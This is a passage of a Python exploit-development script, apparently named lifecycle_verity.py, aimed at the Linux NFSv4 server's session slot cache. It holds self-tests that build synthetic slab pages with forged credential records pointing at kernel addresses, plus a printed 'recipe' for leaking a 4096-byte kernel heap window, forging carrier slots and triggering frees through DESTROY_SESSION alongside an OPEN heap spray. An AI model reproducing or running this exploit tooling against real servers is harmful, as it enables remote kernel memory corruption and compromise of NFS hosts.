    for k in range(1, 6):
        page[0x60 * k:0x60 * k + 0x60] = primed_slot(seqid=1, uid=0x1388 + k,
                                                     gi=0xFFFF888000002000 + 8 * k)
    marked = apply_copy(primed_slot(seqid=2, gi=0xFFFF888000003000), tag_mark())[0]
    page[0x60 * 6:0x60 * 7] = marked
    forged = apply_copy(primed_slot(seqid=2, gi=0), tag_forge(0xFFFF8881000E2700))[0]
    page[0x60 * 7:0x60 * 8] = forged
    frozen = bytearray(primed_slot(seqid=9, gi=0xFFFF888000004000))
    frozen[SL_FLAGS] |= F_INUSE
    page[0x60 * 8:0x60 * 9] = frozen
    blob = bytes(page[SL_DATA:])                  # window starts at Succ+0x47
    recs = scan_blob(blob)
    states = [st for _, st, _ in recs]
    ck(states[:8] == [S_PRIMED, S_PRIMED, S_PRIMED, S_PRIMED, S_PRIMED,
                      S_MARKED, S_FORGED, S_INUSE],
       "scan of a synthetic window (slot 0 is the armed one, hence hidden): %s"
       % (states[:8],))
    ok, prob, counts = preflight_image(blob, targets=(0xFFFF8881000E2700,))
    ck(not ok, "preflight rejects the page: %s" % ([p[1] for p in prob],))
    ck(any(p[1] == S_MARKED for p in prob), "marked slot detected from the blob")
    ck(marked_fingerprint(marked)[:1] == ["gi==GROUP_INFO"]
       or "gi==GROUP_INFO" in marked_fingerprint(marked),
       "fingerprints on the marked image: %s" % (marked_fingerprint(marked),))
    ck("cr_raw==0x0035000000010000 (T=21 mark)" in
       marked_fingerprint(apply_copy(primed_slot(seqid=2),
                                     tag_mark())[0]),
       "T=21 mark carries the measured cr_raw value")

    print("[6] disarm + re-prime restores destroy-safety")
    img3, pl3, _ = apply_copy(img2, tag_disarm())
    safe, why = destroy_safe(img3)
    ck(safe, "after the 64-byte disarm: destroy-safe (%s)" % (why,))
    ck((le32(img3, SL_DATALEN), img3[SL_FLAGS], le32(img3, SL_SEQID)) ==
       (0, FLAG_ARMED, 0), "disarm zeroes datalen, sets flags 0x0e, seqid 0")
    ck(cred_fields(img3)["uid"] == MARK_UID,
       "disarmed uid 0xFFFFFFFE (no AUTH_NULL/AUTH_UNIX request can replay it)")
    img4, pl4, _ = apply_copy(img3, b"")
    ck(pl4["dl"] == 0, "re-prime with an empty tag copies nothing")
    ck(le32(img3, SL_SEQID) + 1 == 1,
       "re-prime must use seqid sl_seqid+1 = 1 (sl_seqid is 0)")

    print("[7] FORGED carriers and the free order")
    c = cred_fields(forged)
    ck((c["gi"], c["raw"], c["targ"], c["gss"]) == (0, 0, 0, 0),
       "forge tag leaves only cr_principal = target")
    ck(c["prin"] == 0xFFFF8881000E2700, "target %#x" % c["prin"])
    ck(destroy_safe(forged)[0] is False,
       "destroy_safe() is False by design for a carrier: DESTROY is the kfree")
    order = sorted([0xAAA0, 0xAAE0, 0xAB20], reverse=True)
    ck(order == [0xAB20, 0xAAE0, 0xAAA0], "free order T,S,A = descending addr")

    print("[8] decision table completeness")
    for st in ALL_STATES:
        n = sum(1 for (s, o) in TABLE if s == st)
        ck(n >= 2, "state %-12s has %d table rows" % (st, n))
    ck(all(v[0] in ("ok", "oob", "fatal", "nop", "mutates")
           for v in TABLE.values()), "all verdicts are in the vocabulary")

    print()
    if FAIL:
        print("FAILED %d check(s)" % len(FAIL))
        return 1
    print("all checks passed")
    return 0


RECIPE = """
Leak-only vehicle verification (C = maxresp_cached, use 100)

BUILD   (socket X_V, fresh client name; never reused -> CLID_INUSE)
  1  EXCHANGE_ID                        -> clid_V
  2  CREATE_SESSION(clid_V, seqid 1, cached=100, maxreqs=42)
  3  for i in 0..41: SEQ(cachethis=0, slot=i, tag=b"", AUTH_UNIX(uid=2000+i,
        gid=0, gids=[..14..]))          -> PRIMED, dl 0
  4  discover Succ() with 21-byte marks on the writers, probe with MARKSEQ
  5  repair every marked slot through its writer with tag_disarm(), then
     re-prime it with step 3 (seqid 1)
  6  forge the 3 carriers: SEQ(w_i, seqid+1, cachethis=1, tag_forge(A|S|T))
     with w_i the discovered predecessor of the carrier slot
  7  choose S* (arm successor) and w = pred(S*) such that
       - w and S* are PRIMED, not carriers, not marked
       - addr(S*) < min(A,S,T) and addr(S*)+0x47+4096 > max(A,S,T)+0x60
         (the window must cover every carrier, so S* sits below them)
       - w is the discovered physical predecessor, Succ(w) == S*

VERIFY  (one pass; rotate S* until every slot index has been seen)
  8  SEQ(w, sl_seqid(w)+1, cachethis=1, tag_arm(4096))     -> ARMED at S*
     (reply is truncated: opcnt=1 with no op body -- do not retry)
  9  SEQ(S*, sl_seqid(S*), cachethis=1, tag=b"", AUTH_NULL) -> 4096-byte blob
     (this also runs the store: S* becomes ARMED_CLEAN)
 10  scan_blob(): recover the 0x60 grid, classify each record,
     preflight_image(blob, targets=(A,S,T))
     abort if: any MARKED/ARMED/INUSE, any non-carrier with cr_principal != 0,
     any cr_group_info not in {0} u our pool, any carrier target not planned
 11  SEQ(w, sl_seqid(w)+1, cachethis=1, tag_disarm())      -> DISARMED at S*
 12  SEQ(S*, 1, cachethis=0, slot=S*, tag=b"", AUTH_UNIX)  -> PRIMED again
 13  optional: one more pass with a different S* to cover the 1-2 slots the
     first window hid (the writer and the armed successor itself)

DESTROY (only with a clean pass 10 for every slot)
 14  SEQ(carrier_session, seqid+1, cachethis=0, slot=k, tag=b"")  (one op)
 15  DESTROY_SESSION(vehicle) inside the same compound as the OPEN spray
     free order T,S,A  <=> ascending slot index  (free_session_slots:1767-1775)

ABORT (never DESTROY)
  * any disagreement between pass 10 and the plan;
  * any MARKED/ARMED record that cannot be disarmed (writer freed or unknown):
    burn the session -- keep renewing it (a SEQUENCE renews the lease) or the
    laundrette frees it after nfsd4_lease and hits the same free path with no
    remote trigger;
  * never send a non-replay SEQUENCE to a FORGED or ARMED slot.
"""


def main(argv):
    if "--recipe" in argv:
        print(RECIPE)
        return 0
    if "--selftest" in argv or len(argv) == 1:
        return selftest()
    print("usage: lifecycle_verity.py [--selftest|--recipe]")
    return 2


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
